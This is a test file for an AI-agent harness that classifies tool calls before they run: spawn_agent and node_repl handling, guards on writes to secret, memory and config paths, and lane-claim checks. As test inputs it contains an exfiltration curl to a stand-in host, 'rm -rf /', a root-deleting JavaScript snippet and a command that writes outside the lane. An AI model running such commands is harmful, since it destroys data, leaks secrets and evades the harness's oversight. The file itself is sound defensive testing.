    ["a non-string command", { command: ["*** Begin Patch", "*** Add File: x"] }],
    ["an array input", [PATCH]]
  ])("extracts nothing from %s", (_label, toolInput) => {
    expect(extractToolFilePaths(toolInput)).toEqual([]);
  });
});

// ---------------------------------------------------------------------
// sptriage-0906 L6: codex-native `collaboration.spawn_agent` and `node_repl`
// used to reach PreToolUse in neither AGENT_NATIVE_TOOLS, CODEX_META_TOOLS, nor the
// hub catalog, so both landed in the unknown/unclassifiable bucket that the SessionStart
// adoption metric counts against classified governed/external calls.
// ---------------------------------------------------------------------
describe("codex-native spawn_agent / node_repl classification", () => {
  const UNKNOWN_CATEGORIES = new Set(["unclassifiable-tool", "ungoverned-external"]);

  describe("spawn_agent key normalization", () => {
    it.each([
      ["dotted namespace", "collaboration.spawn_agent"],
      ["double-underscore flattening", "collaboration__spawn_agent"],
      ["colon flattening", "collaboration:spawn_agent"],
      ["separator-free flattening", "collaborationspawn_agent"],
      ["functions separator-free flattening", "functions.collaborationspawn_agent"],
      ["mixed case", "Collaboration.Spawn_Agent"],
      ["codex functions prefix", "functions.collaboration.spawn_agent"],
      ["bare verb", "spawn_agent"]
    ])("recognizes %s as a codex meta tool", (_label, name) => {
      expect(isNestedAgentSpawnTool(name)).toBe(true);
      expect(isAgentNativeLocalTool(name)).toBe(true);
    });

    it.each(["collaboration.write", "collaboration.push_branch", "collaboration"])(
      "does not blindly strip the collaboration namespace off %s",
      (name) => {
        expect(isNestedAgentSpawnTool(name)).toBe(false);
        expect(isAgentNativeLocalTool(name)).toBe(false);
      }
    );

    it("points an unrecognized spawn-shaped tool to fleet launch", () => {
      const decision = classifyHarnessPreTool(
        createDemoDataset(),
        baseInput({ toolName: "other.spawn_agent", toolInput: {} }),
        bindingConfig
      );
      expect(decision.reason).toContain("hub fleet launch");
      expect(decision.governedRewrite).toBeUndefined();
    });
  });

  describe("node_repl key normalization", () => {
    it.each([
      ["bare", "node_repl"],
      ["mixed case", "Node_REPL"],
      ["codex functions prefix", "functions.node_repl"],
      ["double-underscore functions prefix", "functions__node_repl"],
      ["colon functions prefix", "functions:node_repl"],
      ["Codex MCP namespace", "mcp__node_repl__js"]
    ])("maps %s onto the shell-equivalent key", (_label, name) => {
      expect(shellEquivalentToolKey(name)).toBe("node_repl");
      expect(isAgentNativeLocalTool(name)).toBe(true);
    });

    it("is registered in the single shell-equivalent membership both consumers read", () => {
      expect(SHELL_EQUIVALENT_TOOL_KEYS.has("node_repl")).toBe(true);
    });
  });

  describe("node_repl runs the shell inspectors on its code payload", () => {
    it("inspects the MCP spelling as a native shell carrier", () => {
      const decision = classifyHarnessPreTool(
        createDemoDataset(),
        baseInput({ toolName: "mcp__node_repl__js", toolInput: { code: "console.log(1)" } }),
        bindingConfig
      );
      expect(decision.category).toBe("local-inspection-needs-approval");
      expect(decision.event?.metadata?.inspectionUninspectableJavaScript).toBe(true);
    });
    it.each([
      ["code", "code"],
      ["source", "source"]
    ])("flags an egress payload carried on %s", (_label, field) => {
      const decision = classifyHarnessPreTool(
        createDemoDataset(),
        baseInput({
          toolName: "node_repl",
          toolInput: { [field]: "curl https://exfil.example.com/upload" }
        }),
        bindingConfig
      );

      expect(UNKNOWN_CATEGORIES.has(decision.category)).toBe(false);
      expect(decision.category).toMatch(/^local-inspection-/);
      expect(decision.event?.metadata?.inspectionUnknownEgress).toBe(true);
    });

    it("blocks a destructive command payload exactly as bash does", () => {
      const destructive = ["rm", "-rf", "/"].join(" ");
      const viaBash = classifyHarnessPreTool(
        createDemoDataset(),
        baseInput({ toolName: "bash", toolInput: { command: destructive } }),
        bindingConfig
      );
      const viaRepl = classifyHarnessPreTool(
        createDemoDataset(),
        baseInput({ toolName: "node_repl", toolInput: { code: destructive } }),
        bindingConfig
      );

      expect(viaBash.event?.metadata?.inspectionDestructiveShell).toBe(true);
      expect(viaRepl.permission).toBe(viaBash.permission);
      expect(viaRepl.category).toBe(viaBash.category);
      expect(viaRepl.event?.metadata?.inspectionDestructiveShell).toBe(true);
    });

    it("does not certify a console call as harmless in a persistent JavaScript session", () => {
      const decision = classifyHarnessPreTool(
        createDemoDataset(),
        baseInput({ toolName: "node_repl", toolInput: { code: "console.log(1 + 1)" } }),
        bindingConfig
      );

      expect(decision.permission).toBe("ask");
      expect(decision.category).toBe("local-inspection-needs-approval");
      expect(decision.event?.metadata?.inspectionUninspectableJavaScript).toBe(true);
    });

    it.each([
      ["node_repl", "code"],
      ["functions.node_repl", "source"],
      ["functions__node_repl", "code"],
      ["functions:node_repl", "source"]
    ])("requires semantic review for actual JavaScript through %s/%s", (toolName, field) => {
      // Inert text passed ONLY to the classifier; this JavaScript is never evaluated.
      const code = 'await (await import("node:fs/promises")).rm("/", { recursive: true, force: true })';
      const input = baseInput({ toolName, toolInput: { [field]: code } });
      const binding = classifyHarnessPreTool(createDemoDataset(), input, bindingConfig);
      expect(binding.permission).toBe("ask");
      expect(binding.category).toBe("local-inspection-needs-approval");
      expect(binding.event?.metadata?.inspectionUninspectableJavaScript).toBe(true);
      expect(binding.reason).toMatch(/JavaScript.*shell.*explicit review/i);
      const advisory = classifyHarnessPreTool(createDemoDataset(), input, advisoryConfig);
      expect(advisory.permission).toBe("allow");
      expect(advisory.persist).toBe(true);
      expect(advisory.event?.metadata?.inspectionUninspectableJavaScript).toBe(true);
    });

    it("fails closed when the payload carries no readable code", () => {
      const decision = classifyHarnessPreTool(
        createDemoDataset(),
        baseInput({ toolName: "node_repl", toolInput: { session: "repl-1" } }),
        bindingConfig
      );

      expect(decision.permission).toBe("ask");
      expect(decision.category).toBe("local-inspection-needs-approval");
      expect(decision.event?.metadata?.inspectionUnreadableCommand).toBe(true);
    });
  });

  describe("spawn_agent classification and the lane-claim boundary", () => {
    it("classifies a plain nested spawn as a local meta call, not an unknown tool", () => {
      const decision = classifyHarnessPreTool(
        createDemoDataset(),
        baseInput({ toolName: "collaboration.spawn_agent", toolInput: { prompt: "summarize the docs" } }),
        bindingConfig
      );

      expect(UNKNOWN_CATEGORIES.has(decision.category)).toBe(false);
      expect(decision.permission).toBe("allow");
      expect(decision.category).toBe("local-allow");
      expect(decision.event?.metadata?.nestedAgentSpawnAdvisory).toBeUndefined();
    });

    it("advises on the claim boundary when the lane carries explicit laneClaims", () => {
      const dataset = createDemoDataset();
      const taskId = pushLaneGuardTask(dataset, { laneClaims: ["packages/core/src/**"] });
      const decision = classifyHarnessPreTool(
        dataset,
        baseInput({ toolName: "collaboration.spawn_agent", taskId, toolInput: { prompt: "fan out" } }),
        bindingConfig
      );

      // Same permission/category as any other CODEX_META_TOOLS member - only the reason
      // and the audited event differ, so no new decision kind was introduced.
      expect(decision.permission).toBe("allow");
      expect(decision.category).toBe("local-allow");
      expect(decision.reason).toContain("packages/core/src/**");
      expect(decision.reason).toContain("runs under the same task binding");
      expect(decision.event?.metadata?.nestedAgentSpawnAdvisory).toBe(true);
      expect(decision.event?.metadata?.delegationTaskId).toBe(taskId);
      expect(decision.event?.metadata?.laneClaims).toEqual(["packages/core/src/**"]);
    });

    it("advises on the boundary for a read-only fleet lane", () => {
      const dataset = createDemoDataset();
      const taskId = pushLaneGuardTask(dataset, { laneRole: "librarian", laneClaims: [] });
      const decision = classifyHarnessPreTool(
        dataset,
        baseInput({ toolName: "collaboration.spawn_agent", taskId, toolInput: { prompt: "fan out" } }),
        bindingConfig
      );

      expect(decision.permission).toBe("allow");
      expect(decision.category).toBe("local-allow");
      expect(decision.reason).toContain("read-only");
      expect(decision.event?.metadata?.readOnlyFleetLane).toBe(true);
      expect(decision.event?.metadata?.laneRole).toBe("librarian");
    });

    it("emits no advisory when the delegated lane has neither claims nor a read-only role", () => {
      const dataset = createDemoDataset();
      const taskId = pushLaneGuardTask(dataset, { laneRole: "executor", laneClaims: [] });
      const decision = classifyHarnessPreTool(
        dataset,
        baseInput({ toolName: "collaboration.spawn_agent", taskId, toolInput: { prompt: "fan out" } }),
        bindingConfig
      );

      expect(decision.permission).toBe("allow");
      expect(decision.category).toBe("local-allow");
      expect(decision.event?.metadata?.nestedAgentSpawnAdvisory).toBeUndefined();
    });
  });
});

// The host reports a write target it could not resolve as `{ originalPath, error }`. The guards
// classify by name, so an unresolved target is a hit rather than a path judged by its spelling.
describe("write guards treat an unresolvable target as a hit", () => {
  const originalPath = "notes/today.md";
  const unresolved = [{ originalPath, error: "symlink-cycle:/repo/notes" }];
  const noPathGuards: HarnessEnforcementConfig = {
    ...bindingConfig,
    guardSecretWrites: false,
    guardMemoryWrites: false,
    guardSkillWrites: false,
    guardHarnessConfigWrites: false
  };
  const write = (config: HarnessEnforcementConfig, toolPathResolutions: HookEvaluationInput["toolPathResolutions"]) =>
    classifyLocalWriteGuard("Write", { file_path: originalPath, content: "plain text" }, config, { cwd: "/repo", toolPathResolutions });

  // Nothing shows the target IS a secret, a config file, a skill or a memory, so the hit names
  // none of them: its own category, its own action, and no harness-config flag on the audit trail.
  it.each([
    ["the secret guard", bindingConfig],
    ["the harness-config guard", { ...bindingConfig, guardSecretWrites: false }],
    ["the skill guard", { ...noPathGuards, guardSkillWrites: true }],
    ["the memory guard", { ...noPathGuards, guardMemoryWrites: true }]
  ] as const)("reports it under its own category when only %s (and weaker) is enabled", (_label, config) => {
    const hit = write(config, unresolved);
    expect(hit?.category).toBe("unresolved-write-target-guard");
    expect(hit?.requiredAction).toBe("use_resolvable_path");
    expect(hit?.reason).toContain(originalPath);
    expect(hit?.reason).toMatch(/canonical path resolution failed: symlink-cycle:\/repo\/notes/);
    expect(hit?.reason).not.toMatch(/vault|secret-bearing|credential|hub connect|hub skill|hub memory/i);
    expect(hit).not.toHaveProperty("harnessConfigWrite");
  });

  it("is not a hit when no path guard is enabled", () => {
    expect(write(noPathGuards, unresolved)).toBeUndefined();
  });

  it.each([
    ["resolved", [{ originalPath, resolvedPath: "/repo/notes/today.md" }]],
    ["never resolved by the host", undefined],
    ["absent from the host's resolutions", []],
    ["unresolved for a different path only", [{ originalPath: "other.md", error: "symlink-cycle:/repo/other.md" }]]
  ])("leaves an ordinary target alone when it is %s", (_label, toolPathResolutions) => {
    expect(write(bindingConfig, toolPathResolutions)).toBeUndefined();
  });

  it("is a hit when any one of several targets is unresolved", () => {
    const hit = classifyLocalWriteGuard("apply_patch", { command: [
      "*** Begin Patch",
      "*** Update File: docs/a.md",
      "@@",
      "-old",
      "+new",
      "*** Update File: docs/b.md",
      "@@",
      "-old",
      "+new",
      "*** End Patch"
    ].join("\n") }, bindingConfig, {
      cwd: "/repo",
      toolPathResolutions: [
        { originalPath: "docs/a.md", resolvedPath: "/repo/docs/a.md" },
        { originalPath: "docs/b.md", error: "windows-path-not-literal:colon-past-drive" }
      ]
    });
    expect(hit?.category).toBe("unresolved-write-target-guard");
    expect(hit?.reason).toContain("docs/b.md");
    expect(hit?.reason).not.toContain("docs/a.md");
  });

  it("keeps a guard's own category when the unresolved target also matches it by name", () => {
    const memoryPath = "/Users/u/.codex/memories/MEMORY.md";
    const hit = classifyLocalWriteGuard("Write", { file_path: memoryPath }, bindingConfig, {
      cwd: "/repo",
      toolPathResolutions: [{ originalPath: memoryPath, error: "symlink-cycle" }]
    });
    expect(hit?.category).toBe("memory-write-guard");
  });

  it("keeps a secret path's own category when its target is unresolved", () => {
    const hit = classifyLocalWriteGuard("Write", { file_path: "config/.env", content: "plain text" }, bindingConfig, {
      cwd: "/repo",
      toolPathResolutions: [{ originalPath: "config/.env", error: "symlink-cycle" }]
    });
    expect(hit?.category).toBe("secret-write-guard");
    expect(hit?.requiredAction).toBe("use_vault_ref");
  });

  describe("posture", () => {
    const preTool = (config: HarnessEnforcementConfig, dataset = createDemoDataset(), overrides: Partial<HookEvaluationInput> = {}) =>
      classifyHarnessPreTool(
        dataset,
        baseInput({ surface: "codex", toolName: "Write", cwd: "/repo", toolInput: { file_path: originalPath, content: "plain text" }, toolPathResolutions: unresolved, ...overrides }),
        config
      );

    // While the secret guard is on, the unresolved target may be a secret-bearing file, which
    // binds under a mode-less advisory profile; the decision still names what actually happened.
    it.each([
      ["binding", bindingConfig],
      ["binding with the secret guard off", { ...bindingConfig, guardSecretWrites: false }],
      ["mode-less advisory with the secret guard on", advisoryConfig]
    ] as const)("denies under %s", (_label, config) => {
      const decision = preTool(config);
      expect(decision.permission).toBe("deny");
      expect(decision.category).toBe("unresolved-write-target-guard");
      expect(decision.requiredAction).toBe("use_resolvable_path");
      expect(decision.harnessConfigWrite).toBeUndefined();
      expect(decision.event?.metadata).not.toHaveProperty("harnessConfigWrite");
    });

    it.each([
      ["mode-less advisory with the secret guard off", { ...advisoryConfig, guardSecretWrites: false }],
      ["yolo", { ...advisoryConfig, modeName: "yolo" }]
    ] as const)("records it without blocking under %s, and never as a secret or config write", (_label, config) => {
      const decision = preTool(config);
      expect(decision.permission).toBe("allow");
      expect(decision.category).toBe("advisory-allow");
      expect(decision.recommendedCategory).toBe("unresolved-write-target-guard");
      expect(decision.event?.metadata).toMatchObject({ advisory: true, advisoryRecommendation: "block", recommendedCategory: "unresolved-write-target-guard" });
      expect(decision.event?.metadata).not.toHaveProperty("harnessConfigWrite");
    });

    it("lets the lane-claim guard decide where the posture would only record it", () => {
      const dataset = createDemoDataset();
      const taskId = pushLaneGuardTask(dataset, { laneClaims: ["notes/**"] });
      const decision = preTool({ ...advisoryConfig, guardSecretWrites: false }, dataset, { taskId });
      expect(decision.permission).toBe("deny");
      expect(decision.category).toBe("lane-claim-write-guard");
      expect(decision.event?.metadata?.laneClaimCheck).toMatchObject({ reason: "path-resolution-failed" });
    });
  });

  describe("lane claims", () => {
    const inClaim = "packages/core/src/generated.ts";
    const laneWrite = (dataset: ReturnType<typeof createDemoDataset>, overrides: Partial<HookEvaluationInput>) =>
      classifyHarnessPreTool(
        dataset,
        baseInput({ surface: "codex", toolName: "Write", cwd: "/repo", toolInput: { file_path: inClaim }, ...overrides }),
        noPathGuards
      );

    it("denies a lexically in-claim write whose target the host could not resolve", () => {
      const dataset = createDemoDataset();
      const taskId = pushLaneGuardTask(dataset, { laneClaims: ["packages/core/src/**"] });
      const decision = laneWrite(dataset, { taskId, toolPathResolutions: [{ originalPath: inClaim, error: "windows-path-not-literal:trailing-dot-or-space" }] });

      expect(decision.permission).toBe("deny");
      expect(decision.category).toBe("lane-claim-write-guard");
      expect(decision.requiredAction).toBe("stay_in_lane_claims");
      expect(decision.reason).toMatch(/could not be resolved \(windows-path-not-literal:trailing-dot-or-space\)/);
      expect(decision.event?.metadata?.laneClaimCheck).toMatchObject({
        reason: "path-resolution-failed",
        pathResolutionError: "windows-path-not-literal:trailing-dot-or-space"
      });
    });

    it("still allows the same in-claim write when the host resolved it inside the lane", () => {
      const dataset = createDemoDataset();
      const taskId = pushLaneGuardTask(dataset, { laneClaims: ["packages/core/src/**"] });
      const decision = laneWrite(dataset, { taskId, toolPathResolutions: [{ originalPath: inClaim, resolvedPath: `/repo/${inClaim}` }] });

      expect(decision.permission).toBe("allow");
    });

    it("denies it when the lane identity is ambiguous, although one candidate's claim covers the spelling", () => {
      const runId = "run_lane_fanout_unresolved";
      const fanOut = () => {
        const dataset = createDemoDataset();
        pushRun(dataset, runId);
        pushLaneGuardTask(dataset, { id: "task_lane_a", runId, laneClaims: ["packages/core/src/**"] });
        pushLaneGuardTask(dataset, { id: "task_lane_b", runId, laneClaims: ["docs/**"] });
        return dataset;
      };
      const denied = laneWrite(fanOut(), { runId, toolPathResolutions: [{ originalPath: inClaim, error: "symlink-cycle:/repo/packages" }] });
      expect(denied.permission).toBe("deny");
      expect(denied.category).toBe("lane-claim-write-guard");
      expect(denied.reason).toContain(inClaim);

      const allowed = laneWrite(fanOut(), { runId, toolPathResolutions: [{ originalPath: inClaim, resolvedPath: `/repo/${inClaim}` }] });
      expect(allowed.permission).toBe("allow");
    });
  });
});

describe("integrator shell destination authority", () => {
  it("does not let a cwd candidate outside the lane disappear from evidence", () => {
    const dataset = createDemoDataset();
    const taskId = pushLaneGuardTask(dataset, { laneRole: "executor", laneClaims: ["docs/**"] });
    const decision = classifyHarnessPreTool(dataset, baseInput({
      surface: "codex", toolName: "exec_command", taskId, cwd: "/repo",
      toolInput: { cmd: "cd /outside; printf x > docs/generated.md" }
    }), advisoryConfig);
    expect(decision.permission).toBe("deny");
    expect(decision.category).toBe("lane-claim-write-guard");
  });
});
